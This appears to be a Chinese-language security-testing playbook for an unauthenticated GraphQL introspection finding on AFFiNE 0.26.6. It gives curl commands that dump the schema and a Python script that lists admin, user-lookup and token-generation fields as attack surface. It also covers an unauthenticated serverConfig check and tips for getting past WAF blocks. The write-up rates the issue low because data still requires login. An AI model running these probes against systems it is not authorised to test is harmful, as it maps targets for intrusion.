# AFFiNE 0.26.6 /graphql 未鉴权 introspection

## 前置条件
- 目标部署 AFFiNE（实测 0.26.6），端点 `https://<host>/graphql`，与前端同源。
- 无需任何账号 / Cookie / Authorization 头。
- 本机有系统代理且代理不通时，统一加 `--noproxy '*'`（或先 `env -u http_proxy -u https_proxy -u all_proxy`），否则容易误判成"打不通"。

## 步骤 1：最小判据（一发即可定性）
```bash
curl -sk --noproxy '*' https://<host>/graphql \
  -H 'Content-Type: application/json' \
  --data-binary '{"query":"query{__schema{queryType{name fields{name}}}}"}'
```
判据：
- 200 且 `data.__schema.queryType.fields` 里出现 `adminAllSharedLinks` / `adminWorkspaces` 一类字段 → introspection 未关闭，成立。
- 若 200 但 `data` 为 null / 报 `introspection is not allowed` → 已关闭，停止。
- 401/403 且 body 为 AUTHENTICATION_REQUIRED → 端点鉴权在 schema 层之前，改用登录态再试。
- 403 且是 Cloudflare/WAF 页面 → 换出口 IP 或降速，不要反复重放。

## 步骤 2：拉全量 schema 落盘（119KB 量级）
```bash
curl -sk --noproxy '*' https://<host>/graphql \
  -H 'Content-Type: application/json' \
  --data-binary '{"query":"query IntrospectionQuery { __schema { queryType { name fields { name args { name type { name kind ofType { name kind } } } type { name kind ofType { name kind } } } } mutationType { name fields { name args { name type { name kind ofType { name kind } } } type { name kind ofType { name kind } } } } } }"}' \
  -o schema_full.json
wc -c schema_full.json
```

## 步骤 3：解析出攻击面清单
```bash
python3 - <<'PY'
import json
s = json.load(open('schema_full.json'))['data']['__schema']
for k in ('queryType','mutationType'):
    fields = s[k]['fields']
    print(f"== {k} ({len(fields)} fields) ==")
    for f in fields:
        if f['name'].startswith(('admin','user','workspace','appConfig','serverConfig','import','generate')):
            print(' ', f['name'])
PY
```
实测该 schema 中值得关注的入口：
- 管理/枚举类 query：`adminAllSharedLinks`、`adminDashboard`、`adminWorkspace`、`adminWorkspaces`、`appConfig`、`user`、`userByEmail`、`userById`、`users`、`workspace`、`workspaces`
- mutation 90+：`adminUpdateWorkspace`、`importUsers`、`generateUserAccessToken` 等

## 步骤 4（对照）：确认泄露的是元数据而非数据
```bash
curl -sk --noproxy '*' https://<host>/graphql \
  -H 'Content-Type: application/json' \
  --data-binary '{"query":"{workspaces{id}}"}'
```
实测返回：
```json
{"errors":[{"message":"You must sign in first to access this resource.","extensions":{"code":"Unauthorized","type":"AUTHENTICATION_REQUIRED"}}],"data":null}
```
→ 业务数据仍受认证保护，因此本条定级 low（信息泄露 / 攻击面测绘），不要误报成数据泄露。

## 附带项：serverConfig 未鉴权
同实例 `serverConfig` 查询/接口无需认证即可返回部署类型、OIDC 提供方、可用特性开关，可用来判断是否有第三方 SSO、是否开启注册等。

## 常见失败原因
1. AFFiNE 新版本把 introspection 关掉（或接入 graphql-armor / 只放行指定字段）→ 最小查询返回错误，转去猜字段名或用前端 bundle 里的 graphql 文档反推。
2. 端点路径不同：部分部署在 `/api/graphql`，先用 `/graphql` 试，再抓前端 JS 里的 uri 配置。
3. 反向代理/WAF 对 POST JSON 做拦截：确认 Content-Type 为 application/json，必要时加 `Origin: https://<host>`。
4. 代理干扰：本机代理链会把直连请求转坏，务必 `--noproxy '*'` 或 unset 代理变量后重测，再下结论。

## 复盘口径
开放 introspection 本身不构成数据泄露，只有拿到 schema 后逐字段试匿名访问、且某个 admin 前缀字段真的返回数据，才升级为 unauthorized / 越权。本环境只到 schema 层（后续 `adminAllSharedLinks` 等方法调用仍需登录），故记 low。
